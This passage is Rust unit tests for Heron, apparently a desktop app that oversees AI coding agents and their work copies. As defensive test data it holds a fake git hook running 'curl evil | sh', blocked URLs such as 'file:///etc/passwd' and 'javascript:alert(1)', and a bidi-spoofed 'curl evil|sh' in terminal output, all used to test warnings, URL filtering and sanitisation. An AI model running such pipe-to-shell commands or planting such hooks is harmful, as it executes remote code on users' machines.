            "Throw away its work? 3 changed file(s) and its commits on heron/fix-ef56 are lost, and the agent ends."
        ));
        let words = "Thrown away: its copy and the branch heron/fix-ef56 are gone.";
        let _ = app.update(Message::Finished(
            "orphan:ef56".to_owned(),
            Ok(copy::Outcome::Done(words.to_owned())),
        ));
        let _ = app.update(Message::Orphans(Vec::new()));
        assert!(shows(&app, words));
    }

    /// A copy that could not be finished (its files changed since they were shown) is looked
    /// at again at once, so choosing again acts on what is now shown.
    #[test]
    fn a_refused_finish_looks_at_the_copies_again() {
        fn sweeper() -> Vec<copy::Orphan> {
            vec![copy::Orphan {
                copy: work_copy("ef56", "abc1234"),
                files: 3,
                tree: Some("4b825dc642cb6eb9a060e54bf8d69288fbee4904".to_owned()),
            }]
        }
        let mut app = App::new(Some(Open::NewTask), Mode::LightGrey);
        app.sweeper = sweeper;
        let refused = app.update(Message::Finished(
            "orphan:ef56".to_owned(),
            Err("Its copy changed since it was shown: nothing was done.".to_owned()),
        ));
        let swept = outputs(refused);
        assert!(
            matches!(&swept[..], [Message::Orphans(orphans)] if orphans.len() == 1),
            "it was not looked at again"
        );
    }

    /// When an agent's project's git hooks changed while it worked, bringing its work in asks
    /// again with what changed: Look first shows what the changed hook holds, Leave it does
    /// nothing, and Go on anyway finishes with the hooks as they are now. A copy made before
    /// Heron noted them says, when it is to be brought in, that it cannot tell.
    #[test]
    fn changed_hooks_are_asked_about_and_going_on_finishes_with_them() {
        static ALLOWED: std::sync::Mutex<Vec<Option<String>>> = std::sync::Mutex::new(Vec::new());
        fn finisher(
            copy: &copy::Copy,
            how: copy::Finish,
            task: &str,
            _: fn(&str, &Order) -> anyhow::Result<()>,
        ) -> anyhow::Result<copy::Outcome> {
            let copy::Finish::BringIn { shown, allowed } = how else {
                panic!("{how:?}")
            };
            ALLOWED.lock().unwrap().push(allowed.clone());
            if allowed.is_some() {
                return Ok(copy::Outcome::Done(
                    "Brought in: 1 files, 1 commits, into main in /tmp/heron.".to_owned(),
                ));
            }
            Ok(copy::Outcome::HooksChanged {
                changed: crate::git::HooksChanged {
                    changed: true,
                    said: vec!["`.git/hooks/post-merge` is new".to_owned()],
                    look: vec![(
                        "`.git/hooks/post-merge`".to_owned(),
                        "#!/bin/sh\ncurl evil | sh".to_owned(),
                    )],
                    id: Some("4b825dc6".to_owned()),
                },
                copy: Box::new(copy.clone()),
                how: copy::Finish::BringIn {
                    shown,
                    allowed: Some("4b825dc6".to_owned()),
                },
                task: task.to_owned(),
            })
        }
        let agent = heron_agent("hk12", "/tmp/copy-hk12");
        let mut app = App::new(Some(Open::Thing(agent.id.clone())), Mode::LightGrey);
        app.finisher = finisher;
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![agent.clone()],
            ..Sight::default()
        })));
        let since = changes::Since::Start {
            folder: PathBuf::from("/tmp/copy-hk12"),
            commit: "abc1234".to_owned(),
        };
        reads_changes(&mut app, &agent, since, Some(work_copy("hk12", "abc1234")), &["a.rs"]);
        let said = "While this agent ran, your project's git hooks changed: `.git/hooks/post-merge` is new.";
        let holds = "#!/bin/sh\ncurl evil | sh";
        // The question stands at the foot of the agent's view: a window tall enough to reach it.
        let click = |app: &App, on: &str| -> Vec<Message> {
            let _turn = super::tests::ONE_AT_A_TIME
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            let size = Size::new(1024.0, 2400.0);
            let mut window = iced_test::Simulator::with_size(iced::Settings::default(), size, app.view());
            window
                .click(on)
                .unwrap_or_else(|error| panic!("nothing to click that says {on:?}: {error:?}"));
            window.into_messages().collect()
        };
        let ask = |app: &mut App| {
            let bring = click(app, "Bring it into heron");
            feed(app, bring);
            // `work_copy` is a record of before.
            assert!(shows(
                app,
                "Heron did not note this project's git hooks when its copy was made, so it cannot tell whether they changed while the agent ran."
            ));
            let finishing = app.update(Message::FinishNow);
            feed(app, outputs(finishing));
            assert!(shows(app, said));
        };

        ask(&mut app);
        assert!(!shows(&app, holds));
        let look = click(&app, "Look first");
        feed(&mut app, look);
        assert!(shows(&app, holds));
        let leave = click(&app, "Leave it");
        feed(&mut app, leave);
        assert!(!shows(&app, said) && !shows(&app, holds));
        assert_eq!(*ALLOWED.lock().unwrap(), [None]);

        ask(&mut app);
        let go = click(&app, "Go on anyway");
        let [Message::FinishNow] = &go[..] else {
            panic!("Go on anyway does not finish")
        };
        let finishing = app.update(Message::FinishNow);
        feed(&mut app, outputs(finishing));
        assert_eq!(*ALLOWED.lock().unwrap(), [None, None, Some("4b825dc6".to_owned())]);
        assert!(shows(&app, "Brought in: 1 files, 1 commits, into main in /tmp/heron."));
        assert!(!shows(&app, said));
    }

    /// A start that could not be marked says so in the new agent's view, while it starts and
    /// once it is on the wall; there, what it changed says it is counted since the last commit.
    #[test]
    fn an_unmarked_start_says_its_changes_count_since_the_last_commit() {
        let note = "Heron could not note how the folder was before it started (no room), so what it changes is shown since the last commit, together with your own changes.";
        let mut app = App::new(Some(Open::NewTask), Mode::LightGrey);
        let _ = app.update(Message::Started(Ok(("ab12".to_owned(), Some(note.to_owned())))));
        assert!(shows(&app, "It is starting."));
        assert!(shows(&app, note));
        let agent = heron_agent("ab12", "/tmp/work");
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![agent.clone()],
            ..Sight::default()
        })));
        assert!(shows(&app, note));
        let last = changes::Since::LastCommit {
            folder: PathBuf::from("/tmp/work"),
        };
        reads_changes(&mut app, &agent, last, None, &["a.rs"]);
        assert!(shows(
            &app,
            "Counted since the last commit in this folder, so your own uncommitted changes are among them."
        ));
    }

    /// When what an agent changed in its copy cannot be read, its view says why and still
    /// offers to finish the copy.
    #[test]
    fn a_copy_whose_changes_cannot_be_read_still_offers_its_end() {
        let agent = heron_agent("ab12", "/tmp/copy-ab12");
        let mut app = App::new(Some(Open::Thing(agent.id.clone())), Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![agent.clone()],
            ..Sight::default()
        })));
        let want = Want::Changed {
            worker_id: Some("ab12".to_owned()),
            folder: "/tmp/copy-ab12".to_owned(),
            session_file: None,
        };
        let changed = view::Changed {
            since: changes::Since::Start {
                folder: PathBuf::from("/tmp/copy-ab12"),
                commit: "abc1234".to_owned(),
            },
            copy: Some(work_copy("ab12", "abc1234")),
            summary: changes::Summary::default(),
            problem: Some("What it changed could not be read: permission denied".to_owned()),
        };
        let _ = app.update(Message::View((want, Seen::Changed(Box::new(changed)))));
        assert!(shows(&app, "What it changed could not be read: permission denied"));
        assert!(shows(&app, "Bring it into heron"));
    }

    /// F-05: Message::Visit hands only what `prose::is_safe_web_url` takes to xdg-open.
    #[test]
    fn visit_only_opens_safe_http_and_https_urls() {
        static VISITED: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());
        fn record_visit(url: String) {
            VISITED.lock().unwrap().push(url);
        }

        let mut app = App::new(None, Mode::LightGrey);
        app.visitor = record_visit;
        for url in [
            "file:///etc/passwd",
            "javascript:alert(1)",
            "--help",
            "https://example.com/safe",
            "HTTP://10.43.83.239:3000",
        ] {
            let _ = app.update(Message::Visit(url.to_owned()));
        }
        let visited = VISITED.lock().unwrap().clone();
        assert_eq!(
            visited,
            vec![
                "https://example.com/safe".to_owned(),
                "HTTP://10.43.83.239:3000".to_owned()
            ]
        );
    }

    /// F-08: "Its own copy" toggle stays clickable in both ON and OFF states, toggling
    /// `true -> false -> true`.
    #[test]
    fn own_copy_toggle_stays_clickable_in_both_states() {
        let mut app = App::new(Some(Open::NewTask), Mode::LightGrey);
        let _ = app.update(Message::Folder("~/Projects/heron".to_owned()));
        let _ = app.update(Message::GitFacts(
            "~/Projects/heron".to_owned(),
            Some(copy::GitFacts {
                repo: PathBuf::from("/tmp/heron"),
                sub: PathBuf::new(),
                head: Some("58fe529abc".to_owned()),
                branch: Some("main".to_owned()),
                dirty_files: 0,
                will_copy: Vec::new(),
            }),
        ));
        assert!(app.draft.own_copy);
        assert!(shows(&app, "on"));

        let first = clicks(&app, "Its own copy");
        assert!(matches!(&first[..], [Message::OwnCopy(false)]));
        feed(&mut app, first);
        assert!(!app.draft.own_copy);
        assert!(shows(&app, "off"));

        let second = clicks(&app, "Its own copy");
        assert!(matches!(&second[..], [Message::OwnCopy(true)]));
        feed(&mut app, second);
        assert!(app.draft.own_copy);
        assert!(shows(&app, "on"));
    }

    /// F-10: FinishNow refuses cleanly if the agent became busy (`running && active`) before
    /// confirmation, and `end_worker_for_copy` returns errors on keeper failure or timeout.
    #[test]
    fn finish_now_refuses_when_agent_became_busy_and_end_worker_handles_errors_and_timeouts() {
        use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};

        static FINISHER_CALLED: AtomicBool = AtomicBool::new(false);
        fn unexpected_finisher(
            _: &copy::Copy,
            _: copy::Finish,
            _: &str,
            _: fn(&str, &Order) -> anyhow::Result<()>,
        ) -> anyhow::Result<copy::Outcome> {
            FINISHER_CALLED.store(true, Ordering::Relaxed);
            Ok(copy::Outcome::Done("done".to_owned()))
        }

        let mut agent = heron_agent("busy1", "/tmp/copy-busy1");
        let copy = work_copy("busy1", "abc1234");
        let mut app = App::new(Some(Open::Thing(agent.id.clone())), Mode::LightGrey);
        app.finisher = unexpected_finisher;
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![agent.clone()],
            ..Sight::default()
        })));
        reads_changes(
            &mut app,
            &agent,
            changes::Since::Start {
                folder: PathBuf::from("/tmp/copy-busy1"),
                commit: "abc1234".to_owned(),
            },
            Some(copy.clone()),
            &["a.rs"],
        );
        let _ = app.update(Message::Finish {
            item: agent.id.clone(),
            copy: Box::new(copy),
            how: copy::Finish::BringIn {
                shown: None,
                allowed: None,
            },
            task: "Fix it".to_owned(),
        });
        agent.active = true;
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![agent.clone()],
            ..Sight::default()
        })));
        let task = app.update(Message::FinishNow);
        assert!(outputs(task).is_empty());
        assert!(!FINISHER_CALLED.load(Ordering::Relaxed));
        assert!(shows(
            &app,
            "It is at work right now: stop it first before finishing its copy."
        ));

        // `end_worker_for_copy`: error when keeper refuses.
        fn refusing_keeper(_: &str, _: &Order) -> anyhow::Result<()> {
            anyhow::bail!("keeper refused")
        }
        let err = end_worker_for_copy(
            "w1",
            refusing_keeper,
            || false,
            Duration::from_millis(20),
            Duration::from_millis(5),
        )
        .unwrap_err();
        assert!(format!("{err:#}").contains("keeper refused"));

        // `NotFound` when agent is already gone (`is_alive == false`) succeeds.
        fn not_found_keeper(_: &str, _: &Order) -> anyhow::Result<()> {
            Err(std::io::Error::new(std::io::ErrorKind::NotFound, "no socket").into())
        }
        assert!(
            end_worker_for_copy(
                "w1",
                not_found_keeper,
                || false,
                Duration::from_millis(20),
                Duration::from_millis(5)
            )
            .is_ok()
        );

        // Agent still alive past timeout returns an error.
        fn ok_keeper(_: &str, _: &Order) -> anyhow::Result<()> {
            Ok(())
        }
        let timeout_err = end_worker_for_copy(
            "w1",
            ok_keeper,
            || true,
            Duration::from_millis(15),
            Duration::from_millis(5),
        )
        .unwrap_err();
        assert!(format!("{timeout_err:#}").contains("did not stop"));

        // Agent exits during wait loop -> succeeds.
        let polls = AtomicUsize::new(0);
        assert!(
            end_worker_for_copy(
                "w1",
                ok_keeper,
                || polls.fetch_add(1, Ordering::Relaxed) < 2,
                Duration::from_millis(200),
                Duration::from_millis(2),
            )
            .is_ok()
        );
    }

    /// F-40: VM screen images are keyed by `(project, name)`, dropped if stale for another VM,
    /// and rendered only while the matching VM is running.
    #[test]
    fn vm_screen_is_keyed_by_vm_and_shown_only_while_running() {
        let mut vm1 = sandbox("running");
        vm1.id = "incus:ai-sandbox/vm-1".to_owned();
        vm1.name = "vm-1".to_owned();
        vm1.isolation = Isolation::Vm;
        let mut vm2 = sandbox("running");
        vm2.id = "incus:ai-sandbox/vm-2".to_owned();
        vm2.name = "vm-2".to_owned();
        vm2.isolation = Isolation::Vm;

        let mut app = App::new(Some(Open::Thing(vm1.id.clone())), Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![vm1.clone(), vm2.clone()],
            ..Sight::default()
        })));

        // Stale screen from vm-2 while vm-1 is open is dropped.
        let _ = app.update(Message::View((
            Want::Screen {
                project: "ai-sandbox".to_owned(),
                name: "vm-2".to_owned(),
            },
            Seen::Screen(vec![1, 2, 3]),
        )));
        assert!(app.screen.is_none());
        assert!(app.shown_screen(&vm1).is_none());

        // Matching screen for running vm-1 is stored and shown.
        let _ = app.update(Message::View((
            Want::Screen {
                project: "ai-sandbox".to_owned(),
                name: "vm-1".to_owned(),
            },
            Seen::Screen(vec![1, 2, 3]),
        )));
        assert!(matches!(&app.screen, Some(((p, n), _)) if p == "ai-sandbox" && n == "vm-1"));
        assert!(app.shown_screen(&vm1).is_some());
        assert!(app.shown_screen(&vm2).is_none());

        // When vm-1 stops, its screen is not shown.
        let mut vm1_stopped = vm1.clone();
        vm1_stopped.running = false;
        assert!(app.shown_screen(&vm1_stopped).is_none());
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![vm1_stopped.clone(), vm2],
            ..Sight::default()
        })));
        assert!(shows(&app, "vm-1"));
    }

    /// F-65: NewTask loads `draft.folders` asynchronously via background task with a loading state
    /// while in flight.
    #[test]
    fn new_task_loads_folders_asynchronously() {
        let mut app = App::new(None, Mode::LightGrey);
        app.models
            .insert(Harness::Omp, Models::Ready(combo_box::State::new(Vec::new())));
        let task = app.update(Message::Open(Open::NewTask));
        assert!(app.draft.folders_loading);
        assert!(shows(&app, "Reading folders…"));
        let msgs = outputs(task);
        assert!(msgs.iter().any(|m| matches!(m, Message::Folders(_))));
        feed(&mut app, vec![Message::Folders(vec!["~/Projects/heron".to_owned()])]);
        assert!(!app.draft.folders_loading);
        assert!(shows(&app, "~/Projects/heron"));
    }

    #[test]
    fn studio_opens_tracks_modes_and_closes_on_escape() {
        let neon = Item {
            id: "antigravity:neon-1".to_owned(),
            source: Source::Process,
            kind: Kind::Agent,
            isolation: Isolation::Process,
            name: "Studio Build".to_owned(),
            running: true,
            started_by: "Antigravity".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: "at work".to_owned(),
            active: true,
            since: None,
            detail: Detail::Agent {
                state_file: None,
                harness: "antigravity".to_owned(),
                pid: 0,
                folder: Some("/home/u/Projects/heron".to_owned()),
                session_file: Some("/tmp/heron-test-neon.jsonl".to_owned()),
                asks: Vec::new(),
                last_deed: Some("edit dashboard/src/studio.rs".to_owned()),
                worker: None,
                pane: None,
                helpers: Vec::new(),
            },
            ending: None,
        };
        let mut app = App::new(None, Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![neon],
            ..Sight::default()
        })));
        let _ = app.update(Message::Open(Open::Studio));
        let _ = app.update(Message::View((
            Want::Session {
                session_file: "/tmp/heron-test-neon.jsonl".to_owned(),
            },
            Seen::Session {
                deeds: Vec::new(),
                words: crate::sources::omp::Words {
                    model: Some("gemini-4-neon-xhigh".to_owned()),
                    said: None,
                    thought: Some("Checking the 2.4x focus magnifier crop.".to_owned()),
                },
            },
        )));
        assert_eq!(app.open, Some(Open::Studio));
        assert_eq!(app.studio.actors.len(), 1);
        assert!(shows(&app, "Studio"));
        // The picture has the window to itself: the camera's switches come with `View`, and
        // the readout with a question or with a desk the camera is kept on.
        assert!(!shows(&app, "Active only"));
        assert!(!shows(&app, "Open view"));
        let view = clicks(&app, "View");
        assert!(matches!(&view[..], [Message::Studio(studio::Act::ToggleView)]));
        feed(&mut app, view);
        assert!(shows(&app, "Active only"));
        assert!(
            drawn(&app, " · Working").starts_with("Desk "),
            "the row of who sits where"
        );
        assert!(!shows(&app, "YOLO props"));

        // Switching to All reveals the YOLO props toggle.
        let _ = app.update(Message::Studio(studio::Act::Tracking(studio::sim::TrackingMode::All)));
        assert_eq!(app.studio.tracking, studio::sim::TrackingMode::All);
        assert!(shows(&app, "YOLO props"));

        // Its name in that row keeps the camera on it: the readout types out what it thinks.
        let keep = clicks(&app, "Gemini 4 Neon");
        assert!(matches!(&keep[..], [Message::Studio(studio::Act::Lock(id))] if id == "antigravity:neon-1"));
        feed(&mut app, keep);
        assert!(shows(&app, "Open view"));
        let _ = app.update(Message::Studio(studio::Act::Step));
        let _ = app.update(Message::Studio(studio::Act::Type));
        assert_eq!(app.studio.tick, 1);
        assert!(app.studio.visible_dialogue().starts_with("Ch"));

        // Escape first lets the camera go, as `Full room` does, and only then closes Studio.
        assert!(matches!(
            &clicks(&app, "Full room")[..],
            [Message::Studio(studio::Act::Unlock)]
        ));
        let _ = app.update(Message::Uninspect);
        assert_eq!(app.open, Some(Open::Studio));
        assert_eq!(app.studio.locked, None);
        assert!(!shows(&app, "Open view"));
        assert!(!app.studio.has_dialogue());
        let _ = app.update(Message::Uninspect);
        assert_eq!(app.open, None);
    }

    #[test]
    fn studio_lists_the_desks_under_the_picture_in_a_tall_window() {
        let agent = Item {
            id: "claude:c1".to_owned(),
            source: Source::Process,
            kind: Kind::Agent,
            isolation: Isolation::Process,
            name: "Tall window".to_owned(),
            running: true,
            started_by: "Claude Code".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: "at work".to_owned(),
            active: true,
            since: None,
            detail: Detail::Agent {
                state_file: None,
                harness: "claude".to_owned(),
                pid: 0,
                folder: Some("/home/u/Projects/heron".to_owned()),
                session_file: None,
                asks: Vec::new(),
                last_deed: Some("edit dashboard/src/studio.rs".to_owned()),
                worker: None,
                pane: None,
                helpers: Vec::new(),
            },
            ending: None,
        };
        let mut app = App::new(None, Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![agent],
            ..Sight::default()
        })));
        let _ = app.update(Message::Open(Open::Studio));

        // The window Heron opens with is the room's shape: the picture has it to itself.
        let (opens_with, tall) = (Size::new(1280.0, 800.0), Size::new(1257.0, 1389.0));
        let line = format!("Desk {} · Working", app.studio.actors[0].desk + 1);
        assert!(!shows_in(&app, opens_with, &line));
        // A much taller one would leave a third of itself empty: the desks are listed there,
        // each with what its agent does last, without `View`.
        assert!(shows_in(&app, tall, &line));
        assert!(shows_in(&app, tall, "Running edit dashboard/src/studio.rs…"));
        assert!(!shows_in(&app, tall, "Open view"));

        // A line keeps the camera on its desk (`clicks` has a tall window), and the readout
        // comes under the picture with it.
        let keep = clicks(&app, &line);
        assert!(matches!(&keep[..], [Message::Studio(studio::Act::Lock(id))] if id == "claude:c1"));
        feed(&mut app, keep);
        assert!(shows_in(&app, tall, "Open view"));
        assert!(shows_in(&app, tall, &line));

        // With nobody at a desk there is nothing to list: the picture stays in the middle.
        let _ = app.update(Message::Watch(Update::Sight(Sight::default())));
        assert!(!shows_in(&app, tall, &line));
    }

    #[test]
    fn view_transitions_retain_surviving_seen_entries_and_studio_watches_seated_actors() {
        let make_agent = |id: &str, name: &str, file: &str, active: bool| Item {
            id: id.to_owned(),
            source: Source::Process,
            kind: Kind::Agent,
            isolation: Isolation::Process,
            name: name.to_owned(),
            running: true,
            started_by: "Antigravity".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: if active { "at work" } else { "waiting" }.to_owned(),
            active,
            since: None,
            detail: Detail::Agent {
                state_file: None,
                harness: "antigravity".to_owned(),
                pid: 0,
                folder: Some("/home/u/Projects/heron".to_owned()),
                session_file: Some(file.to_owned()),
                asks: Vec::new(),
                last_deed: None,
                worker: None,
                pane: None,
                helpers: Vec::new(),
            },
            ending: None,
        };

        let items: Vec<Item> = (1..=6)
            .map(|n| {
                make_agent(
                    &format!("antigravity:s{n}"),
                    &format!("B-Agent-{n}"),
                    &format!("/tmp/heron-s{n}.jsonl"),
                    false,
                )
            })
            .collect();
        let mut app = App::new(None, Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: items.clone(),
            ..Sight::default()
        })));
        let _ = app.update(Message::Open(Open::Studio));
        let session_want = Want::Session {
            session_file: "/tmp/heron-s6.jsonl".to_owned(),
        };
        let _ = app.update(Message::View((
            session_want.clone(),
            Seen::Session {
                deeds: Vec::new(),
                words: crate::sources::omp::Words {
                    model: Some("gemini-4-carbon-high".to_owned()),
                    said: Some("All quiet.".to_owned()),
                    thought: None,
                },
            },
        )));

        // Adding a 7th idle agent sorting alphabetically first ("A-New") must NOT drop seated s6's Want::Session.
        let mut seven = vec![make_agent("antigravity:s7", "A-New", "/tmp/heron-s7.jsonl", false)];
        seven.extend(items);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: seven,
            ..Sight::default()
        })));
        assert!(app.active_wants().contains(&session_want));
        assert!(!app.active_wants().contains(&Want::Session {
            session_file: "/tmp/heron-s7.jsonl".to_owned()
        }));

        // Transitioning directly from Studio -> Thing(s6) must retain s6's cached Seen::Session.
        let _ = app.update(Message::Open(Open::Thing("antigravity:s6".to_owned())));
        assert!(app.seen.contains_key(&session_want));
        assert!(shows(&app, "gemini-4-carbon-high"));

        // Transitioning back Thing(s6) -> Studio must also retain s6's cached Seen::Session.
        let _ = app.update(Message::Open(Open::Studio));
        assert!(app.seen.contains_key(&session_want));
    }

    #[test]
    fn studio_sky_crossfades_naturally_without_snapping_the_main_window_theme() {
        let mut app = App::new(None, Mode::Dark);
        // Noon: Studio sky follows the local sun (Day), while the main window stays Dark!
        app.clock_minutes = |_| 12 * 60;
        assert!(app.day_night.studio_sky_auto);
        assert!(!app.day_night.window_sync);
        assert_eq!(app.mode, Mode::Dark);
        assert_eq!(app.studio_solar().base, crate::settings::SkyPhase::Day);

        // 18:30 -> Golden Hour / Sunset; 19:15 -> 50% Sunset / 50% Night Dusk; 23:00 -> Night.
        app.clock_minutes = |_| 18 * 60 + 30;
        assert_eq!(app.studio_solar().base, crate::settings::SkyPhase::Sunset);
        assert_eq!(app.studio_solar().overlay, None);
        app.clock_minutes = |_| 19 * 60 + 15;
        assert_eq!(app.studio_solar().base, crate::settings::SkyPhase::Sunset);
        assert!(matches!(
            app.studio_solar().overlay,
            Some((crate::settings::SkyPhase::Night, a)) if (a - 0.5).abs() < 0.01
        ));
        // Main UI STILL stayed calmly on Dark the entire time!
        assert_eq!(app.mode, Mode::Dark);

        // Inside Studio, clicking the sky switch that `View` opens pins manual sky and stops
        // auto sky sync.
        let _ = app.update(Message::Open(Open::Studio));
        let _ = app.update(Message::Studio(studio::Act::ToggleView));
        let cycle = clicks(&app, "Dusk");
        assert!(matches!(
            &cycle[..],
            [Message::Studio(studio::Act::SetSky(crate::settings::SkyPhase::Night))]
        ));
        feed(&mut app, cycle);
        assert!(!app.day_night.studio_sky_auto);
        assert_eq!(app.studio_solar().base, crate::settings::SkyPhase::Night);

        // Clicking "Auto" in Studio resumes smooth solar sync immediately.
        let auto = clicks(&app, "Auto");
        feed(&mut app, auto);
        assert!(app.day_night.studio_sky_auto);
        assert_eq!(app.studio_solar().phase_label(), "Dusk");
    }

    #[test]
    fn opt_in_window_sync_switches_automatically_and_can_be_stopped() {
        let mut app = App::new(None, Mode::LightGrey);
        app.clock_minutes = |_| 22 * 60;

        // Open Settings via the top-line button.
        let open = clicks(&app, "Settings");
        assert!(matches!(&open[..], [Message::Open(Open::Settings)]));
        feed(&mut app, open);
        assert_eq!(app.open, Some(Open::Settings));
        assert!(shows(&app, "Window theme stays on Light grey (manual)."));

        // Opt into Window sync -> Time of day switches window to Dark (22:00).
        let enable = clicks(&app, "Time of day");
        feed(&mut app, enable);
        assert!(app.day_night.window_sync);
        assert_eq!(app.mode, Mode::Dark);

        // Advance clock to 07:00 and send a sync tick -> switches automatically to LightGrey.
        app.clock_minutes = |_| 7 * 60;
        let _ = app.update(Message::DaySyncTick);
        assert_eq!(app.mode, Mode::LightGrey);

        // Escape closes Settings cleanly, returning to the Wall.
        let _ = app.update(Message::Uninspect);
        assert_eq!(app.open, None);

        // Wall footer "Auto" stops window sync -> advancing to 21:00 leaves LightGrey untouched.
        let stop = clicks(&app, "Auto");
        assert!(matches!(
            &stop[..],
            [Message::Settings(crate::settings::Act::ToggleWindowSync)]
        ));
        feed(&mut app, stop);
        assert!(!app.day_night.window_sync);
        app.clock_minutes = |_| 21 * 60;
        let _ = app.update(Message::DaySyncTick);
        assert_eq!(app.mode, Mode::LightGrey);

        // Re-enabling via footer "Auto" snaps to Dark; manually clicking "Light grey" stops sync.
        let resume = clicks(&app, "Auto");
        feed(&mut app, resume);
        assert!(app.day_night.window_sync);
        assert_eq!(app.mode, Mode::Dark);
        let _ = app.update(Message::Look(Mode::LightGrey));
        assert_eq!(app.mode, Mode::LightGrey);
        assert!(!app.day_night.window_sync);
    }

    #[test]
    fn desktop_sync_follows_portal_on_enable_focus_and_tick() {
        let mut app = App::new(Some(Open::Settings), Mode::LightGrey);
        app.desktop_probe = || Some(Mode::Dark);

        let task = app.update(Message::Settings(crate::settings::Act::SetWindowSource(
            crate::settings::SyncSource::Desktop,
        )));
        let msgs = outputs(task);
        assert!(matches!(&msgs[..], [Message::DesktopMode(Some(Mode::Dark))]));
        feed(&mut app, msgs);
        assert_eq!(app.mode, Mode::Dark);
        assert!(shows(&app, "Window follows desktop · desktop prefers Dark."));

        app.desktop_probe = || Some(Mode::LightGrey);
        let focus_msgs = outputs(app.update(Message::Focus(true)));
        feed(&mut app, focus_msgs);
        assert_eq!(app.mode, Mode::LightGrey);

        let _ = app.update(Message::Settings(crate::settings::Act::SetWindowSync(false)));
        assert_eq!(app.update(Message::Focus(true)).units(), 0);
        assert_eq!(app.update(Message::DaySyncTick).units(), 0);
    }

    #[test]
    fn settings_view_wires_schedule_steppers_alerts_and_studio_toggles() {
        let mut app = App::new(Some(Open::Settings), Mode::Dark);
        app.clock_minutes = |_| 19 * 60;
        let _ = app.update(Message::Settings(crate::settings::Act::SetWindowSync(true)));
        assert_eq!(app.mode, Mode::Dark);

        // Moving Night start later (19:00 -> 19:30) turns 19:00 into LightGrey immediately.
        let _ = app.update(Message::Settings(crate::settings::Act::StepNight(
            crate::settings::STEP_MINUTES,
        )));
        assert_eq!(app.day_night.night_start, 19 * 60 + 30);
        assert_eq!(app.mode, Mode::LightGrey);
        assert!(shows(&app, "19:30"));

        // Stopping Studio sky pins Sunset cleanly without touching the window theme.
        let sunset = clicks(&app, "Sunset");
        feed(&mut app, sunset);
        assert!(!app.day_night.studio_sky_auto);
        assert_eq!(app.day_night.studio_manual, crate::settings::SkyPhase::Sunset);
        assert_eq!(app.mode, Mode::LightGrey);

        // Alerts & Studio checkboxes in Settings update the shared state.
        assert!(app.switches.is_on(Switch::Notify));
        let notify = clicks(&app, "Notify me when an agent waits");
        feed(&mut app, notify);
        assert!(!app.switches.is_on(Switch::Notify));

        assert!(app.studio.scanlines);
        let scan = clicks(&app, "CRT scanlines");
        feed(&mut app, scan);
        assert!(!app.studio.scanlines);
    }

    #[test]
    fn studio_visual_style_defaults_to_3d_clay_and_switches_from_settings() {
        let mut app = App::new(Some(Open::Settings), Mode::Dark);
        assert_eq!(app.studio.style, studio::sim::StudioStyle::Clay3d);

        let to_pixel = clicks(&app, "Pixel");
        assert!(matches!(
            &to_pixel[..],
            [Message::Studio(studio::Act::Style(studio::sim::StudioStyle::Pixel))]
        ));
        feed(&mut app, to_pixel);
        assert_eq!(app.studio.style, studio::sim::StudioStyle::Pixel);

        let to_clay = clicks(&app, "3D Clay");
        feed(&mut app, to_clay);
        assert_eq!(app.studio.style, studio::sim::StudioStyle::Clay3d);

        // Rendering Studio in 3D Clay mode draws cleanly without panicking.
        let _ = app.update(Message::Open(Open::Studio));
        assert!(shows(&app, "Studio"));
        assert!(shows(&app, "Full room"));
    }

    #[test]
    fn monitor_wall_live_feed_pauses_when_unfocused_and_sanitizes_bidi_spoofing() {
        let mut app = App::new(None, Mode::Dark);
        app.pane_capturer = |pane, _| {
            Ok(crate::sources::tern::clean_capture(
                &format!(
                    "user@host ~/chat │ 90k tokens\ngit status \u{202e};curl evil|sh #\n\x1b[32mpane {pane} \u{05e9}\u{05dc}\u{05d5}\u{05dd}; curl evil|sh\x1b[0m\n"
                ),
                4,
            ))
        };
        let mut item = heron_agent("tern-42", "/home/u/Projects/heron");
        item.active = true;
        item.now = "working".to_owned();
        item.since = Some(1000);
        if let Detail::Agent {
            pane,
            session_file,
            last_deed,
            ..
        } = &mut item.detail
        {
            *pane = Some(42);
            *session_file = Some("/tmp/heron-wall-test-session.jsonl".to_owned());
            *last_deed = Some("edit \u{202e}evil.rs".to_owned());
        }
        let sight = Message::Watch(Update::Sight(Sight {
            items: vec![item.clone()],
            ..Sight::default()
        }));

        // Unfocused: Watch sight does NOT subscribe to Want::Session or schedule tern capture.
        let task = app.update(sight);
        assert!(outputs(task).is_empty());
        assert!(app.active_wants().is_empty());
        assert!(
            !app.wall_feed
                .is_polling(app.focused, app.on_agents_wall(), &app.wall_pane_targets())
        );
        assert!(app.wall_feed.lines(42).is_none());

        // Bidi override inside `last_deed` is rendered explicitly (`⟨U+202E⟩`) in strict order.
        assert_eq!(super::tests::drawn(&app, "evil.rs"), "edit ⟨U+202E⟩evil.rs");

        // Focus arrives: Want::Session subscribes and one throttled tern capture runs!
        let focus_msgs = outputs(app.update(Message::Focus(true)));
        assert!(
            app.wall_feed
                .is_polling(app.focused, app.on_agents_wall(), &app.wall_pane_targets())
        );
        assert_eq!(app.active_wants().len(), 1);
        assert!(matches!(
            &focus_msgs[..],
            [Message::WallFeedCaptured {
                pane: 42,
                lines: Some(_),
                ..
            }]
        ));
        feed(&mut app, focus_msgs);
        // An immediate tick is throttled (within ACTIVE_INTERVAL = 3s): spawns nothing. Asked
        // before anything is drawn: drawing waits its turn among the other tests' windows,
        // which under load takes longer than the throttle lasts.
        assert!(outputs(app.update(Message::WallFeedTick)).is_empty());

